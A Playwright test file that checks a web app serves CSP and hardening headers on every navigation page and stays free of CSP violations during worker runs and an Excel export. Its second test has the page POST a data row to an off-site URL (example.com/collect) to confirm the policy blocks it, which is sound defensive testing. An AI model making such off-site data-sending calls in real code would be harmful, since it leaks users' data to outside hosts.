import { expect, test } from "@playwright/test";
import { NAV_ITEMS } from "../src/components/layout/nav";

/**
 * SECURITY.md §2 (ADR-072): every page is served with the CSP and hardening headers, and the
 * app runs under it: no CSP violation on any page in the navigation, the Backtest Lab (workers)
 * finishes and an Excel export (blob download) still works.
 */
test("security headers on every page, and no CSP violation while the app runs", async ({
  page,
}) => {
  test.setTimeout(180_000);
  await page.addInitScript(() => {
    (window as unknown as { cspViolations: string[] }).cspViolations = [];
    document.addEventListener("securitypolicyviolation", (e) => {
      (window as unknown as { cspViolations: string[] }).cspViolations.push(
        `${e.violatedDirective} ${e.blockedURI}`,
      );
    });
  });
  const violations: string[] = [];
  const collect = async () => {
    violations.push(
      ...(await page.evaluate(
        () => (window as unknown as { cspViolations: string[] }).cspViolations,
      )),
    );
  };

  for (const item of NAV_ITEMS) {
    const response = await page.goto(item.href);
    const headers = response!.headers();
    const csp = headers["content-security-policy"] ?? "";
    expect(csp, item.href).toContain("connect-src 'self'");
    expect(csp, item.href).toContain("frame-ancestors 'none'");
    expect(headers["x-content-type-options"], item.href).toBe("nosniff");
    expect(headers["x-frame-options"], item.href).toBe("DENY");
    expect(headers["referrer-policy"], item.href).toBe("no-referrer");
    await expect(page.locator("main h1").first()).toBeVisible({
      timeout: 60_000,
    });
    await page.waitForTimeout(500);
    await collect();
  }

  // Workers: the Backtest Lab runs its engine off the main thread.
  await page.goto("/backtest");
  await expect(page.getByText(/^Backtest ready:/)).toBeAttached({
    timeout: 120_000,
  });
  await collect();

  // Blob download: the Business Case workbook.
  await page.goto("/business-case");
  const exportButton = page.getByRole("button", { name: "Export Excel" });
  await expect(exportButton).toBeEnabled({ timeout: 120_000 });
  const [download] = await Promise.all([
    page.waitForEvent("download"),
    exportButton.click(),
  ]);
  expect(download.suggestedFilename()).toMatch(/\.xlsx$/);
  await collect();

  expect(violations).toEqual([]);
});

test("CSP self-check: an off-site request from the page is blocked", async ({
  page,
}) => {
  await page.goto("/data");
  const result = await page.evaluate(async () => {
    const seen: string[] = [];
    document.addEventListener("securitypolicyviolation", (e) =>
      seen.push(e.violatedDirective),
    );
    let blocked = false;
    try {
      await fetch("https://example.com/collect", {
        method: "POST",
        body: "row",
      });
    } catch {
      blocked = true;
    }
    await new Promise((r) => setTimeout(r, 200));
    return { blocked, seen };
  });
  expect(result.blocked).toBe(true);
  expect(result.seen).toContain("connect-src");
});
